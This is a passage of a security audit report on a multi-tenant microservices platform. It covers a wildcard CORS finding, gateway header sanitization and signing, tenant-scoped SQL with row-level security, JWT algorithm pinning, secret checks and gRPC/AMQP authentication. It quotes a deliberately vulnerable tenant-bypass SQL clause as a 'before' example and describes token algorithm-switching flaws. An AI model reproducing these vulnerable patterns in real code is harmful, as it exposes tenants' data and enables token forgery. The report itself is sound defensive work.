  - `services/search-service/src/app.ts:39`
  - `services/audit-service/src/app.ts:48`
- **Classification**:
  - **CWE**: CWE-942 (Permissive Cross-origin Resource Sharing Policy)
  - **CVSS v3.1**: **3.7 (Low)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N`
- **Root Cause Analysis**:
  All operational services default to wildcard CORS (`origin: process.env.CORS_ORIGIN || '*'`).
- **Step-by-Step Production-Grade Remediation Plan**:
  Configure an explicit allowlist of trusted origins for `CORS_ORIGIN` in production.
- **Verification Testing Strategy**:
  Verify CORS middleware respects configured origin allowlist.

---

## 4. Inter-Service Security & Systemic Hardening Architecture

To remediate the discovered vulnerabilities systematically across the microservices ecosystem, four architectural hardening pillars must be established:

### 4.1 Perimeter Header Invariant Enforcement
Downstream microservices rely on the API Gateway to validate client tokens and inject identity headers. To prevent perimeter bypass:
1. **Unconditional Gateway Header Sanitization**:
   The API Gateway ingress middleware must unconditionally delete all internal headers from incoming external requests:
   ```ts
   app.use((req: Request, _res: Response, next: NextFunction) => {
     delete req.headers['x-user-id'];
     delete req.headers['x-user-email'];
     delete req.headers['x-user-role'];
     delete req.headers['x-internal-secret'];
     delete req.headers['x-gateway-signature'];
     delete req.headers['x-tenant-verified'];
     delete req.headers['x-auth-method'];
     delete req.headers['x-federated-provider'];
     next();
   });
   ```
2. **Cryptographic Gateway Signatures**:
   The gateway must sign forwarded internal headers using an HMAC-SHA256 signature (`x-gateway-signature`) computed from a timestamp, user ID, tenant ID, and the internal secret. Downstream services must verify `x-gateway-signature` before trusting incoming headers.

### 4.2 Zero-Trust Multi-Tenant Database Query Isolation
The practice of appending `OR tenant_id = 'default'` to SQL WHERE clauses must be completely eradicated:
1. **Strict Tenant Scoping**:
   All repository queries must parameterize `tenant_id` and match strictly on the caller's tenant:
   ```sql
   -- BEFORE (Vulnerable):
   WHERE id = $1 AND (tenant_id = $2 OR tenant_id = 'default')

   -- AFTER (Hardened):
   WHERE id = $1 AND tenant_id = $2
   ```
2. **Platform Super-Admin Partition**:
   Querying platform default records (`tenant_id = 'default'`) must be permitted only when:
   - The authenticated user's tenant ID is `'default'`, and
   - The user's role is `'ADMIN'` or `'SUPER_ADMIN'`.
3. **PostgreSQL Row-Level Security (RLS)**:
   For defense-in-depth, enable Row-Level Security on tenant-partitioned tables:
   ```sql
   ALTER TABLE orders.orders ENABLE ROW LEVEL SECURITY;
   CREATE POLICY order_tenant_isolation ON orders.orders
     FOR ALL
     USING (tenant_id = current_setting('app.current_tenant_id', true));
   ```

### 4.3 Cryptographic Token & Algorithm Security
1. **Algorithm Pinning**:
   Token verification in both `api-gateway` and `iam-service` must strictly pin the algorithm:
   ```ts
   jwt.verify(token, publicKey, { algorithms: ['RS256'] });
   ```
   Dynamic algorithm switching based on the unverified token header (`alg: "HS256"`) must be removed entirely.
2. **Fail-Fast Secret Management**:
   The system must reject hardcoded fallback credentials in production:
   ```ts
   if (process.env.NODE_ENV === 'production') {
     if (!process.env.INTERNAL_SERVICE_SECRET || process.env.INTERNAL_SERVICE_SECRET.includes('dev-')) {
       throw new Error('FATAL: Production INTERNAL_SERVICE_SECRET must be configured with high entropy.');
     }
     if (!process.env.JWT_SECRET || process.env.JWT_SECRET.includes('dev-')) {
       throw new Error('FATAL: Production JWT_SECRET must be configured with high entropy.');
     }
   }
   ```
3. **HKDF Key Derivation**:
   AES-256 data encryption keys must be derived using standard HKDF (RFC 5869) or PBKDF2 with dedicated salts, never single-iteration SHA-256 hashes of `JWT_SECRET`.

### 4.4 Inter-Service gRPC & Message Authenticity
1. **gRPC Authentication Interceptors**:
   Every microservice gRPC server must register a metadata interceptor that validates incoming calls:
   - Verify `call.metadata.get('x-internal-secret')` matches `process.env.INTERNAL_SERVICE_SECRET` using timing-safe equality.
   - If missing or invalid, immediately return gRPC status code `UNAUTHENTICATED` (16).
2. **Network Isolation**:
   In `docker-compose.yml`, host port mappings for internal gRPC services (50051–50063) must be removed, binding them strictly within the internal Docker bridge network (`microservices-net`).
3. **AMQP HMAC Signatures**:
   All domain events published to RabbitMQ must carry an HMAC-SHA256 signature in message headers:
   ```ts
   const signature = crypto
     .createHmac('sha256', process.env.INTERNAL_SERVICE_SECRET!)
     .update(JSON.stringify(payload))
     .digest('hex');
   ```
   Consumers must verify this signature and validate the payload using Zod before processing.

---

## 5. Audit Sign-off and Status

### 5.1 Audit Status
- **Audit Phase**: Complete
- **Build Status**: Verified (`npm run build:all` exit 0, all 14 microservices build cleanly)
- **Test Status**: Baseline verified (over 391 passing automated unit/integration/E2E tests)
- **Vulnerabilities Documented**: **49 of 49 Identified**
  - **7 Critical Risk**
  - **16 High Risk**
  - **18 Medium Risk**
  - **8 Low Risk**

### 5.2 Next Steps & Remediation Roadmap
1. **Milestone 2 — Remediation Implementation**:
   - Implement production-grade code remediations across all 14 microservices following the remediation plans documented in Section 3 and Section 4.
   - Maintain full backwards compatibility for all inter-service contracts (`.proto` definitions, event schemas, and HTTP endpoints).
   - Ensure all builds (`npm run build:all`) and existing tests continue to pass without regression.
2. **Milestone 3 — Automated Verification Testing**:
   - Author targeted automated verification tests exercising each remediated vulnerability to prove complete resolution.
   - Execute the full test suite and forensic audit to confirm zero remaining vulnerabilities.

---
*Report certified by Teamwork Security Engineering Subsystem.*
